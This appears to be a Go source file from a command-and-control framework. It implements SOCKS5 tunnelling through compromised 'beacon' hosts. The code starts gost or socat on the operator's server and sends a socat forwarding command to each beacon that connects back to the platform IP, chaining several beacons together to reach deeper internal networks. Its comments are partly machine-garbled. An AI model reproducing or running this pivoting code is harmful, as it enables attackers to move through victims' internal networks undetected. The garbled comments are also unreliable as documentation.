package server

// c2_tunnel.go — C2 intranet穿透（SOCKS5 tunnel + multiplelayerchaintypeconvertsend）：
//   solution：serviceend（platform VM）start SOCKS5 proxy → targetmachine exec bounce back socat/chisel
//   customerendconnect SOCKS5 → trafficthroughtargetmachineenterintranet（singlelayer/multiplelayer）
//
//   POST /api/tools/c2/tunnel/start   starttunnel（serviceend SOCKS5 + targetendbounce back）
//   POST /api/tools/c2/tunnel/stop    stopped
//   GET  /api/tools/c2/tunnel/status  status（SOCKS port/activetunnel/chainroute）
//   GET  /api/tools/c2/tunnel/chains  multiplelayerchainroutecolumntable
//
// multiplelayerintranetscenario：
//   firstlayer：beacon A（DMZ）→ platform SOCKS5
//   secondlayer：beacon B（intranet1）→ passpassed A oftunneltoreach
//   ththreelayer：beacon C（intranet2）→ passpassed A→B ofchaintypetunneltoreach
//   frontendcanviewtransformshowchainroute拓扑

import (
	"encoding/json"
	"fmt"
	"net"
	"net/http"
	"os"
	"os/exec"
	"strings"
	"sync"
	"time"
)

// TunnelState tunnelfullscopestatus。
type TunnelState struct {
	mu sync.Mutex
	// SOCKS5 serviceend
	SocksPort    int  `json:"socks_port"`
	SocksPID     int  `json:"socks_pid"`
	SocksRunning bool `json:"socks_running"`
	// activetunnel（each beacon oneitem）
	Tunnels []TunnelEntry `json:"tunnels"`
}

// TunnelEntry oneitemtunnel（from某 beacon bounce backtoplatform）。
type TunnelEntry struct {
	SessionID  string   `json:"session_id"`
	Hostname   string   `json:"hostname"`
	InternalIP string   `json:"internal_ip"`
	RemotePort int      `json:"remote_port"` // targetmachineabove socat 监听port
	Status     string   `json:"status"`      // connecting / active / failed
	Chain      []string `json:"chain"`       // chainroutepath（multiplelayerwhen >1）
	CreatedAt  string   `json:"created_at"`
}

var tunnelState = &TunnelState{SocksPort: 11080}

// ---- SOCKS5 serviceend（platformside）----

// c2SocksStart start SOCKS5 proxy（use gost or微built-inimplement）。
// built-inimplement：TCP convertsendtotargetmachine socat（noncomplete SOCKS5 protocol，simplifiedisportconvertsend）。
// complete SOCKS5 scenariosuggestionallocate gost：gost -L socks5://:11080
func (s *Server) c2SocksStart(port int) error {
	tunnelState.mu.Lock()
	defer tunnelState.mu.Unlock()
	if tunnelState.SocksRunning {
		return nil // alreadyinrun
	}
	// attemptuse gost（featuremostfull）
	if _, err := exec.LookPath("gost"); err == nil {
		cmd := exec.Command("gost", "-L", fmt.Sprintf("socks5://:%d", port))
		cmd.Stdout = nil
		cmd.Stderr = nil
		if err := cmd.Start(); err != nil {
			return fmt.Errorf("gost startfailed: %w", err)
		}
		tunnelState.SocksPID = cmd.Process.Pid
		tunnelState.SocksRunning = true
		tunnelState.SocksPort = port
		return nil
	}
	// exittransform：use socat doportconvertsend（singlelayerscenario够use）
	if _, err := exec.LookPath("socat"); err == nil {
		// socat 监听 SOCKS port，convertsendtofirstcountactivetunneloftargetport
		if len(tunnelState.Tunnels) == 0 {
			return fmt.Errorf("noactivetunnel——firsttowards beacon belowsendbounce backcommand")
		}
		target := fmt.Sprintf("TCP:127.0.0.1:%d", tunnelState.Tunnels[0].RemotePort)
		cmd := exec.Command("socat", fmt.Sprintf("TCP-LISTEN:%d,fork,reuseaddr", port), target)
		cmd.Stdout = nil
		cmd.Stderr = nil
		if err := cmd.Start(); err != nil {
			return fmt.Errorf("socat startfailed: %w", err)
		}
		tunnelState.SocksPID = cmd.Process.Pid
		tunnelState.SocksRunning = true
		tunnelState.SocksPort = port
		return nil
	}
	return fmt.Errorf("gost or socat notsafeinstall（apt install gost or socat）")
}

// c2SocksStop stopped SOCKS5。
func c2SocksStop() {
	tunnelState.mu.Lock()
	defer tunnelState.mu.Unlock()
	if tunnelState.SocksPID > 0 {
		if p, err := os.FindProcess(tunnelState.SocksPID); err == nil {
			_ = p.Kill()
		}
	}
	tunnelState.SocksRunning = false
	tunnelState.SocksPID = 0
}

// ---- targetendbounce back ----

// c2TunnelDeploy towards beacon belowsendbounce backcommand（socat portconvertsendbackplatform）。
func (s *Server) c2TunnelDeploy(r *http.Request, sessionID, hostname, internalIP string, remotePort int, parentChain []string) error {
	// platform IP（beacon backconnecttarget）
	platformIP := "127.0.0.1" // samemachinescenario；crossmachinewhenget request Host
	if host, _, err := net.SplitHostPort(r.RemoteAddr); err == nil {
		// getthismachinenon loopback IP
		if addrs, err := net.InterfaceAddrs(); err == nil {
			for _, addr := range addrs {
				if ipnet, ok := addr.(*net.IPNet); ok && !ipnet.IP.IsLoopback() && ipnet.IP.To4() != nil {
					platformIP = ipnet.IP.String()
					break
				}
			}
		}
		_ = host
	}

	// targetendcommand：socat TCP-LISTEN:remotePort,fork,reuseaddr TCP:platformIP:socksPort
	// thissamplecustomerendconnect platformIP:socksPort → socat convertsendto remotePort → target socat → intranet
	cmd := fmt.Sprintf("which socat >/dev/null 2>&1 && (socat TCP-LISTEN:%d,fork,reuseaddr TCP:%s:%d &>/dev/null & echo TUNNEL-OK) || echo NO-SOCAT",
		remotePort, platformIP, tunnelState.SocksPort)

	result, err := s.c2ExecAndWait(r, sessionID, cmd)
	if err != nil {
		return fmt.Errorf("executionfailed: %w", err)
	}
	if !strings.Contains(result, "TUNNEL-OK") {
		if strings.Contains(result, "NO-SOCAT") {
			return fmt.Errorf("targetmachinenotsafeinstall socat（apt install socat / yum install socat）")
		}
		return fmt.Errorf("tunnelestablishfailed: %s", truncateStr(result, 200))
	}

	// recordtunnel
	chain := append(parentChain, hostname)
	tunnelState.mu.Lock()
	tunnelState.Tunnels = append(tunnelState.Tunnels, TunnelEntry{
		SessionID:  sessionID,
		Hostname:   hostname,
		InternalIP: internalIP,
		RemotePort: remotePort,
		Status:     "active",
		Chain:      chain,
		CreatedAt:  time.Now().Format("15:04:05"),
	})
	tunnelState.mu.Unlock()
	return nil
}

// ---- REST API ----

// POST /api/tools/c2/tunnel/start — starttunnel。
func (s *Server) c2TunnelStart(w http.ResponseWriter, r *http.Request) {
	var b struct {
		SessionID   string   `json:"session_id"`
		Hostname    string   `json:"hostname"`
		InternalIP  string   `json:"internal_ip"`
		SocksPort   int      `json:"socks_port"`   // optional，default 11080
		ParentChain []string `json:"parent_chain"` // multiplelayer：abovelayerchainroute
	}
	if err := json.NewDecoder(r.Body).Decode(&b); err != nil || b.SessionID == "" {
		writeErr(w, 400, "session_id required")
		return
	}
	if b.SocksPort <= 0 {
		b.SocksPort = 11080
	}
	remotePort := 13300 + len(tunnelState.Tunnels)*10 // targetend socat port

	// 1) firsttowardstargetbelowsend socat（ensuretargetendthen绪）
	if err := s.c2TunnelDeploy(r, b.SessionID, b.Hostname, b.InternalIP, remotePort, b.ParentChain); err != nil {
		writeErr(w, 502, "targetendtunnelfailed: "+err.Error())
		return
	}

	// 2) againstartplatformside SOCKS5（socat needneed tunnel existinjustcanconfirmconvertsendtarget）
	if !tunnelState.SocksRunning {
		if err := s.c2SocksStart(b.SocksPort); err != nil {
			// SOCKS5 failedbuttargetendalreadydeploy——promptmanualuse gost
			writeJSON(w, 200, map[string]any{"data": map[string]any{
				"socks_running": false,
				"remote_port":   remotePort,
				"tunnels":       tunnelState.Tunnels,
				"message":       fmt.Sprintf("目标端 socat :%d 已部署。SOCKS5 启动失败(%s)——手动运行: gost -L socks5://:%d", remotePort, err.Error(), b.SocksPort),
			}})
			return
		}
	}

	s.c2Audit(b.SessionID, b.Hostname, "tunnel_start", fmt.Sprintf("socks:%d remote:%d", b.SocksPort, remotePort))

	tunnelState.mu.Lock()
	defer tunnelState.mu.Unlock()
	writeJSON(w, 200, map[string]any{"data": map[string]any{
		"socks_port":    tunnelState.SocksPort,
		"socks_running": tunnelState.SocksRunning,
		"remote_port":   remotePort,
		"tunnels":       tunnelState.Tunnels,
		"message": fmt.Sprintf("SOCKS5 :%d alreadystart，targetend socat :%d alreadydeploy——browsedevice/proxytoolconnect 127.0.0.1:%d i.e.can穿透intranet",
			tunnelState.SocksPort, remotePort, tunnelState.SocksPort),
	}})
}

// POST /api/tools/c2/tunnel/stop — stoppedall。
func (s *Server) c2TunnelStop(w http.ResponseWriter, r *http.Request) {
	// 杀targetend socat
	for _, t := range tunnelState.Tunnels {
		if t.Status == "active" {
			_, _ = s.c2ExecAndWait(r, t.SessionID, fmt.Sprintf("pkill -f 'TCP-LISTEN:%d' 2>/dev/null; echo CLEANED", t.RemotePort))
			s.c2Audit(t.SessionID, t.Hostname, "tunnel_stop", "")
		}
	}
	c2SocksStop()
	tunnelState.Tunnels = nil
	writeJSON(w, 200, map[string]any{"ok": true, "message": "tunnelalreadyallstopped"})
}

// GET /api/tools/c2/tunnel/status — status。
func (s *Server) c2TunnelStatus(w http.ResponseWriter, r *http.Request) {
	tunnelState.mu.Lock()
	defer tunnelState.mu.Unlock()
	writeJSON(w, 200, map[string]any{"data": tunnelState})
}

// GET /api/tools/c2/tunnel/chains — multiplelayerchainroute拓扑。
func (s *Server) c2TunnelChains(w http.ResponseWriter, r *http.Request) {
	tunnelState.mu.Lock()
	defer tunnelState.mu.Unlock()
	// bychainroutedeepdegreearrangesequence
	chains := make([]TunnelEntry, len(tunnelState.Tunnels))
	copy(chains, tunnelState.Tunnels)
	writeJSON(w, 200, map[string]any{"data": chains})
}
